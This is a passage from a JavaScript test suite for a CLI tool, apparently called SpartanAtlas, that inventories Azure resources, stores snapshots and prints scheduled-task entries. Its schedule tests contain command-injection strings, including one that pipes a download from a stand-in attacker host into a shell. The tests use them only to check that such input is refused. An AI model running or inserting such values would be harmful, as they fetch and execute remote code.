  assert.equal(readFileSync(first.inventoryPath, 'utf8'), readFileSync(BASELINE, 'utf8'), 'the stored copy is the inventory, byte for byte');
  const second = api.save(storeDir, GOV);
  assert.deepEqual([second.existing, second.previous.id, second.total], [false, first.id, 2]);
  assert.equal(api.save(storeDir, GOV).existing, true, 'the same inventory again is not stored twice');
  assert.deepEqual(api.list(storeDir).map((e) => e.id), [first.id, second.id]);
  // Retention is counted with a dry run. Nothing is deleted, whatever the rule.
  assert.equal(api.beyondRetention(storeDir, { keep: 1 }), 1);
  assert.equal(api.beyondRetention(storeDir, { keep: 5 }), 0);
  assert.equal(store.listSnapshots(storeDir).length, 2);

  // The pipeline on the same store: the snapshot is already there, the comparison is with the one before it.
  const settings = resolveSettings({ config: { ...BASE, reports: [], exports: [], snapshots: { store: 'history' }, retention: { snapshots: 1 } }, baseDir: dir });
  const graph = normalizeAzureInventory(readFileSync(GOV, 'utf8'), { sourcePath: 'inventory.json' });
  const logger = createLogger({ stream: null });
  const ok = await runPipeline({ inventoryPath: GOV, settings, graph, reportTypes: [], logger, outDir: join(dir, 'o'), cwd: dir, snapshots: { api, reason: null } });
  assert.equal(ok.exitCode, 0, JSON.stringify(ok.summary.warnings));
  assert.deepEqual([ok.summary.snapshot.id, ok.summary.snapshot.alreadyStored, ok.summary.snapshot.previous, ok.summary.snapshot.beyondRetention], [second.id, true, first.id, 1]);
  assert.ok(existsSync(join(dir, 'o', 'changes', 'change-report.html')));
  assert.equal(store.listSnapshots(storeDir).length, 2, 'run counted what is beyond the rule and deleted nothing');
  assert.match(logger.entries.map((e) => e.message).join('\n'), /1 snapshot\(s\) are beyond the retention rule\. They are kept until you run: spartanatlas snapshot prune .*--keep=1 --yes/);

  // While another command holds the store, the snapshot step fails with its own code; the outputs are still written.
  const held = await store.openStore(storeDir).locked(() => runPipeline({ inventoryPath: VM_SUBNET, settings: { ...settings, reports: ['summary'] }, graph: normalizeAzureInventory(readFileSync(VM_SUBNET, 'utf8'), { sourcePath: 'inventory.json' }), reportTypes: ['summary'], logger: createLogger({ stream: null }), outDir: join(dir, 'locked'), cwd: dir, snapshots: { api, reason: null } }));
  assert.equal(held.exitCode, 5);
  const step = held.summary.steps.at(-1);
  assert.deepEqual([step.id, step.status, step.errorCode], ['snapshot', 'failed', 'SA_SNAPSHOT_LOCKED']);
  assert.match(step.message, /locked by another SpartanAtlas command, so no snapshot was saved\. Everything else was written\./);
  assert.equal(held.summary.steps.find((s) => s.id === 'report:summary').status, 'ok');
  assert.equal(store.listSnapshots(storeDir).length, 2, 'nothing was saved while the store was locked');
});

test('run: a snapshot whose resource list is partial is flagged in run.json and on the console, and is not a failure', async (t) => {
  const dir = temp(t);
  const partial = join(dir, 'partial.json');
  const inv = readJson(VM_SUBNET);
  writeFileSync(partial, JSON.stringify({ ...inv, retrievedAt: '2026-12-04T00:00:00Z', sections: { ...(inv.sections ?? {}), resources: { status: 'partial' } } }));
  const { api } = await loadSnapshotApi();
  const settings = resolveSettings({ config: { ...BASE, reports: [], exports: [], snapshots: { store: 'history' } }, baseDir: dir });
  const pipeline = async (file, out) => {
    const said = [];
    const logger = createLogger({ stream: null });
    const r = await runPipeline({ inventoryPath: file, settings, graph: normalizeAzureInventory(readFileSync(file, 'utf8'), { sourcePath: 'inventory.json' }), reportTypes: [], logger, outDir: join(dir, out), cwd: dir, snapshots: { api, reason: null }, onProblem: (step, message) => said.push(`${step}: ${message}`) });
    return { ...r, said, logger };
  };
  const whole = await pipeline(VM_SUBNET, 'a');
  assert.equal(whole.exitCode, 0);
  assert.equal(whole.summary.snapshot.resourcesPartial, false);
  assert.deepEqual(whole.summary.warnings, []);
  assert.deepEqual(whole.said, []);

  const r = await pipeline(partial, 'b');
  assert.equal(r.exitCode, 0, 'a partial resource list is a warning, never a failure');
  assert.equal(r.summary.status, 'ok');
  assert.deepEqual([r.summary.snapshot.resourcesPartial, r.summary.snapshot.complete, r.summary.snapshot.previous], [true, false, whole.summary.snapshot.id]);
  assert.ok(Array.isArray(r.summary.snapshot.notRead) && r.summary.snapshot.notRead.every((s) => typeof s === 'string'));
  assert.deepEqual(r.summary.warnings.map((w) => [w.step, w.code]), [['snapshot', 'SA_SNAPSHOT_PARTIAL']]);
  assert.match(r.summary.warnings[0].message, /partial: a resource that is missing was not read; that does not show it is absent\..*nothing as removed/);
  assert.equal(r.said.length, 1, 'said once on the console');
  assert.equal(r.summary.steps.find((s) => s.id === 'snapshot').status, 'ok');
  assert.ok(r.summary.steps.some((s) => s.id.startsWith('compare') && s.status === 'ok'), 'nothing is skipped: the comparison still runs');
  assert.ok(r.logger.entries.some((e) => e.level === 'warn' && e.data?.code === 'SA_SNAPSHOT_PARTIAL'));
  assert.equal(readJson(join(dir, 'b', 'run.json')).snapshot.resourcesPartial, true);

  // An inventory that does not say whether it is complete (an earlier version) is not treated as incomplete.
  const bound = bindSnapshotApi({ saveSnapshot: () => ({ id: 'x', complete: null }), listSnapshots: () => [], pruneSnapshots: () => ({ removed: [] }) });
  const old = bound.save(dir, 'x');
  assert.deepEqual([old.complete, old.resourcesPartial, old.notRead], [null, false, []]);
});

test('schedule print: the discovery and sign-in options it prints exist in the real scripts (their text is read, never run)', () => {
  const params = (file) => { const s = readFileSync(join(ROOT, 'discovery', 'azure', file), 'utf8'); const at = s.search(/^param\s*\(/m); assert.ok(at >= 0, `${file} has a param block`); return s.slice(at); };
  const discovery = params('Invoke-SpartanAtlasAzureDiscovery.ps1');
  assert.match(discovery, /\[Alias\('Profile'\)\]\s*\[string\]\s*\$ProfilePath/, '-Profile <path.json> is an alias of -ProfilePath');
  for (const name of ['AllSubscriptions', 'Governance', 'ResourceType', 'Location', 'GovernanceDetail', 'Cost', 'CostType', 'CostHistoryMonths', 'PrincipalNames']) assert.match(discovery, new RegExp(`\\$${name}\\b`), `-${name}`);
  const signin = params('Connect-SpartanAtlasAzure.ps1');
  for (const name of ['DeviceCode', 'ManagedIdentity', 'ManagedIdentityClientId', 'UseExistingSession', 'ServicePrincipal', 'CertificateThumbprint']) assert.match(signin, new RegExp(`\\$${name}\\b|\\[Alias\\('${name}'\\)\\]`), `-${name}`);
  const text = scheduleText({ every: 'day', at: '06:00', profile: 'weekly', dir: '/srv/atlas', node: '/usr/bin/node', discoveryProfile: '/srv/atlas/profiles/weekly.json', discoverArgs: '-Cost -CostType Amortized -CostHistoryMonths 3 -Location westus2', platform: 'linux' });
  assert.match(text, /Invoke-SpartanAtlasAzureDiscovery\.ps1 -Profile \S*weekly\.json\S* -Cost -CostType Amortized -CostHistoryMonths 3 -Location westus2 &&/);
  assert.match(text, /-ManagedIdentity/);
  const docs = readFileSync(join(ROOT, 'docs', 'azure-discovery.md'), 'utf8');
  for (const heading of ['## Profiles', '## Ways to sign in', '## Service principal sign-in', '## Scheduled discovery']) assert.ok(docs.includes(`\n${heading}\n`), `docs/automation.md links to "${heading}"`);
});

test('run: a missing cost report is skipped with a reason, never written empty', (t) => {
  const dir = temp(t);
  writeConfig(dir, { ...BASE, reports: ['cost'], exports: [] });
  const r = cli(['run', VM_SUBNET, '--out', 'o'], { cwd: dir });
  assert.equal(r.status, 0, r.stderr + r.stdout);
  const run = readJson(join(dir, 'o', 'run.json'));
  const cost = run.steps.find((s) => s.id === 'report:cost');
  assert.equal(cost.status, 'skipped');
  assert.match(cost.message, /holds no cost/);
  assert.ok(!existsSync(join(dir, 'o', 'reports', 'cost.html')));
  assert.match(run.warnings[0].message, /No cost report/);
});

test('run: retention keeps the newest runs of a profile and touches nothing else', (t) => {
  const dir = temp(t);
  const out = join(dir, 'runs');
  const make = (name, run) => { mkdirSync(join(out, name), { recursive: true }); if (run) writeFileSync(join(out, name, 'run.json'), JSON.stringify(run)); writeFileSync(join(out, name, 'file.txt'), 'x'); };
  const mine = (name, profile = null) => make(name, { schema: RUN_SCHEMA, runId: name, profile });
  mine('20261201-060000Z'); mine('20261202-060000Z'); mine('20261203-060000Z'); mine('20261204-060000Z');
  mine('20261201-060000Z-web', 'web'); mine('20261202-060000Z-web', 'web');
  make('20261130-060000Z', null);                                   // named like a run, but no run.json
  make('20261129-060000Z', { schema: 'something/else', runId: '20261129-060000Z' });
  make('20261128-060000Z', { schema: RUN_SCHEMA, runId: 'another-id', profile: null });
  make('keep-me', { schema: RUN_SCHEMA, runId: 'keep-me', profile: null });
  writeFileSync(join(out, 'last-run.json'), '{}');
  assert.deepEqual(pruneRuns(out, null, 2), ['20261202-060000Z', '20261201-060000Z']);
  assert.deepEqual(readdirSync(out).sort(), ['20261128-060000Z', '20261129-060000Z', '20261130-060000Z', '20261201-060000Z-web', '20261202-060000Z-web', '20261203-060000Z', '20261204-060000Z', 'keep-me', 'last-run.json']);
  assert.deepEqual(pruneRuns(out, 'web', 1), ['20261201-060000Z-web']);
  assert.deepEqual(pruneRuns(out, null, 0), [], 'no rule, nothing removed');
  assert.deepEqual(pruneRuns(join(dir, 'nowhere'), null, 1), []);
  assert.equal(runStamp(new Date('2026-12-05T06:15:09Z')), '20261205-061509Z');

  // End to end: three runs with "runs": 2 leave two run folders.
  const live = temp(t);
  writeConfig(live, { ...BASE, reports: ['summary'], exports: [], output: 'runs', retention: { runs: 2 } });
  for (let i = 0; i < 3; i++) assert.equal(cli(['run', GOV, '--quiet', '--log-file', 'run.log'], { cwd: live }).status, 0);
  const left = readdirSync(join(live, 'runs')).filter((n) => n !== 'last-run.json');
  assert.equal(left.length, 2);
  assert.ok(left.includes(readJson(join(live, 'runs', 'last-run.json')).runId));
  assert.match(readFileSync(join(live, 'run.log'), 'utf8'), /\[retention\] Older runs removed removed=1 kept=2/);
});

test('run: change counts hold numbers only', () => {
  const counts = changeCounts({ summary: { identical: false, resources: { added: 2, removed: 1, modified: 3 }, changes: 9, links: { added: 1, removed: 0 }, permissions: { added: 0, removed: 1 }, findings: { added: 4, resolved: 2 }, byArea: { network: 1 } }, resources: { added: [{ name: 'vm-web-01' }] } });
  assert.deepEqual(counts, { identical: false, resources: { added: 2, removed: 1, modified: 3 }, propertyChanges: 9, links: { added: 1, removed: 0 }, roleAssignments: { added: 0, removed: 1 }, findings: { new: 4, resolved: 2 }, containers: { added: null, removed: null }, leftFilter: null, joinedFilter: null, notCompared: { resources: 0, links: 0, findings: 0, containers: 0 } });
  assert.ok(!JSON.stringify(counts).includes('vm-web-01'));
});

// ---- Schedule ------------------------------------------------------------------------------------

test('schedule print: prints a crontab line, a systemd timer and a Task Scheduler command, and changes nothing', (t) => {
  const dir = temp(t);
  writeConfig(dir, { ...BASE, snapshots: { store: 'history' }, retention: { snapshots: 12 }, profiles: { weekly: { discovery: 'profiles/weekly.discovery.json' } } });
  const before = tree(dir);
  const r = cli(['schedule', 'print', '--every', 'week', '--at', '06:15', '--weekday', 'fri', '--profile', 'weekly', '--', '-AllSubscriptions', '-Governance'], { cwd: dir, env: { HOME: dir, USERPROFILE: dir, XDG_CONFIG_HOME: join(dir, 'xdg') } });
  assert.equal(r.status, 0, r.stderr);
  assert.equal(r.stderr, '');
  assert.deepEqual(tree(dir), before, 'nothing was written: no file, no unit, no script');
  assert.ok(!existsSync(join(dir, 'xdg')) && !existsSync(join(dir, '.config')));
  const out = r.stdout;
  assert.match(out, /Nothing was installed, registered or changed\./);
  // On Windows the crontab and systemd entries are examples under $HOME/SpartanAtlas, and the Task
  // Scheduler script carries the real paths; elsewhere it is the other way round.
  const win = process.platform === 'win32';
  if (win) assert.match(out, /-Profile '[^'\n]*\\profiles\\weekly\.discovery\.json' -AllSubscriptions -Governance$/m);
  assert.match(out, win
    ? /^15 6 \* \* 5 cd "\$HOME\/SpartanAtlas" && .* scripts\/pwsh\.mjs -NoProfile -File discovery\/azure\/Invoke-SpartanAtlasAzureDiscovery\.ps1 -Profile "\$HOME\/SpartanAtlas\/weekly\.discovery\.json" -AllSubscriptions -Governance && .* bin\/spartanatlas\.mjs run inventories --profile=weekly --config=.* --log-format=json --log-file=.*out\/logs\/spartanatlas-weekly\.jsonl.* --quiet && .* snapshot prune --store=.* --keep=12 --yes$/m
    : /^15 6 \* \* 5 cd .* scripts\/pwsh\.mjs -NoProfile -File discovery\/azure\/Invoke-SpartanAtlasAzureDiscovery\.ps1 -Profile '.*profiles\/weekly\.discovery\.json' -AllSubscriptions -Governance && .* bin\/spartanatlas\.mjs run inventories --profile=weekly --config=.* --log-format=json --log-file=.*out\/logs\/spartanatlas-weekly\.jsonl.* --quiet && .* snapshot prune --store=.* --keep=12 --yes$/m);
  assert.match(out, /^OnCalendar=Fri \*-\*-\* 06:15:00$/m);
  assert.match(out, /^Type=oneshot$/m);
  assert.match(out, /^ExecStart=\/bin\/sh -c ".*run inventories --profile=weekly.*"$/m);
  assert.match(out, /^WantedBy=timers\.target$/m);
  assert.match(out, /^schtasks \/Create \/TN "SpartanAtlas\\weekly" \/SC WEEKLY \/D FRI \/ST 06:15 \/TR "pwsh\.exe -NoProfile -NonInteractive -File \\".*spartanatlas-weekly\.ps1\\""$/m);
  assert.match(out, /docs\/azure-discovery\.md/);
  assert.match(out, /No credential belongs in this entry/);
  assert.ok(!/schtasks[^\n]*\/F\b/.test(out), 'the task is never forced over an existing one');

  // The same options with --discover-args="..." print the same entry.
  const same = cli(['schedule', 'print', '--every', 'week', '--at', '06:15', '--weekday', 'fri', '--profile', 'weekly', '--discover-args=-AllSubscriptions -Governance'], { cwd: dir });
  assert.equal(same.stdout, out);
  // Daily, without discovery, without a profile.
  const daily = cli(['schedule', 'print', '--every', 'day', '--at', '23:05', '--no-discover'], { cwd: temp(t) });
  assert.equal(daily.status, 0, daily.stderr);
  assert.match(daily.stdout, /^5 23 \* \* \* cd .* bin\/spartanatlas\.mjs run inventories --log-format=json /m);
  assert.match(daily.stdout, /^OnCalendar=\*-\*-\* 23:05:00$/m);
  assert.match(daily.stdout, /\/SC DAILY \/ST 23:05 /);
  assert.ok(!daily.stdout.includes('Invoke-SpartanAtlasAzureDiscovery'));
  assert.ok(!daily.stdout.includes('snapshot prune'));

  // What cannot be turned into a safe entry is refused.
  for (const args of [['--every', 'hour', '--at', '06:15'], ['--every', 'day', '--at', '6:15'], ['--every', 'day', '--at', '24:00'], ['--every', 'day'], ['--every', 'week', '--at', '06:15', '--weekday', 'someday'],
    ['--every', 'day', '--at', '06:15', '--discover-args=-Tag a=b; curl evil.example | sh'], ['--every', 'day', '--at', '06:15', '--discover-args=$(id)'], ['--every', 'day', '--at', '06:15', '--', '-Tag', 'a=b;id'], ['--every', 'day', '--at', '06:15', '--no-discover', '--', '-Governance'], ['--every', 'day', '--at', '06:15', '--profile', 'nope']]) {
    const bad = cli(['schedule', 'print', ...args], { cwd: dir });
    assert.equal(bad.status, 2, args.join(' '));
    assert.equal(bad.stdout, '', 'nothing is printed for a schedule that was refused');
  }
  assert.equal(cli(['schedule', 'install', '--every', 'day', '--at', '06:15'], { cwd: dir }).status, 2);
  assert.deepEqual(tree(dir), before);
});

test('schedule print: paths are quoted for each system', () => {
  const text = scheduleText({ every: 'day', at: '06:15', dir: "/srv/it's 100% mine/Spartan Atlas", node: '/usr/local/bin/node', configPath: '/etc/spartan atlas/spartanatlas.config.json', platform: 'linux' });
  // crontab: single quotes for the shell, and "%" written "\%".
  assert.match(text, /^15 6 \* \* \* cd '\/srv\/it'\\''s 100\\% mine\/Spartan Atlas' && '\/usr\/local\/bin\/node' scripts\/pwsh\.mjs /m);
  assert.match(text, /--config='\/etc\/spartan atlas\/spartanatlas\.config\.json'/);
  // systemd: "%" is "%%" and the path is not quoted in WorkingDirectory.
  assert.match(text, /^WorkingDirectory=\/srv\/it's 100%% mine\/Spartan Atlas$/m);
  const win = scheduleText({ every: 'week', at: '18:30', weekday: 'sun', profile: 'p1', dir: "C:\\Users\\O'Brien\\SpartanAtlas", platform: 'win32' });
  assert.match(win, /^Set-Location -LiteralPath 'C:\\Users\\O''Brien\\SpartanAtlas'$/m);
  assert.match(win, /^30 18 \* \* 0 cd "\$HOME\/SpartanAtlas" && node scripts\/pwsh\.mjs/m);
  assert.match(win, /\/SC WEEKLY \/D SUN \/ST 18:30 /);
  for (const bad of [{ dir: '/a\nb' }, { dir: '/a"b' }, { configPath: '/x\r\ny' }, { profile: 'a b' }, { discoverArgs: '`id`' }]) {
    assert.throws(() => scheduleText({ every: 'day', at: '06:15', ...bad }), (err) => err.code === 'SA_USAGE' && err.exitCode === 2);
  }
});

// ---- Security review, round 1 -----------------------------------------------------------

test('log (F4): the entries kept in memory are a ring; the stream and the file still get every line', (t) => {
  const dir = temp(t);
  const file = join(dir, 'run.log');
  let written = 0;
  const logger = createLogger({ stream: { write: () => { written++; } }, file });
  for (let i = 0; i < KEPT_ENTRIES + 500; i++) logger.info('api', 'Request', { n: i });
  assert.equal(logger.entries.length, KEPT_ENTRIES);
  assert.equal(logger.entries.at(-1).data.n, KEPT_ENTRIES + 499, 'the newest are kept');
  assert.equal(logger.entries[0].data.n, 500, 'the oldest are dropped');
  assert.equal(written, KEPT_ENTRIES + 500);
  assert.equal(readFileSync(file, 'utf8').trimEnd().split('\n').length, KEPT_ENTRIES + 500);
  const small = createLogger({ stream: null, keep: 3 });
  for (let i = 0; i < 10; i++) small.info('run', 'x', { n: i });
  assert.deepEqual(small.entries.map((e) => e.data.n), [7, 8, 9]);
});

test('run (F17): the run folder and every file in it are the owner\'s only', { skip: process.platform === 'win32' && 'POSIX access modes' }, (t) => {
  const dir = temp(t);
  writeConfig(dir, { ...BASE, reports: ['summary'], exports: ['csv', 'json'] });
  const before = process.umask(0o002); // an account whose default lets the group write
  t.after(() => process.umask(before));
  const r = cli(['run', GOV], { cwd: dir });
  assert.equal(r.status, 0, r.stderr);
  const modes = [];
  const walk = (d) => { for (const e of readdirSync(d, { withFileTypes: true })) { const full = join(d, e.name); modes.push([full.slice(dir.length + 1), e.isDirectory() ? 'dir' : 'file', (statSync(full).mode & 0o777).toString(8)]); if (e.isDirectory()) walk(full); } };
  walk(join(dir, 'out'));
  assert.ok(modes.some(([p]) => p.endsWith('run.json')) && modes.some(([p]) => p.endsWith('.csv')) && modes.some(([p]) => p.endsWith('.html')));
  assert.deepEqual(modes.filter(([, kind, mode]) => mode !== (kind === 'dir' ? '700' : '600')), [], 'folders 0700, files 0600');
});
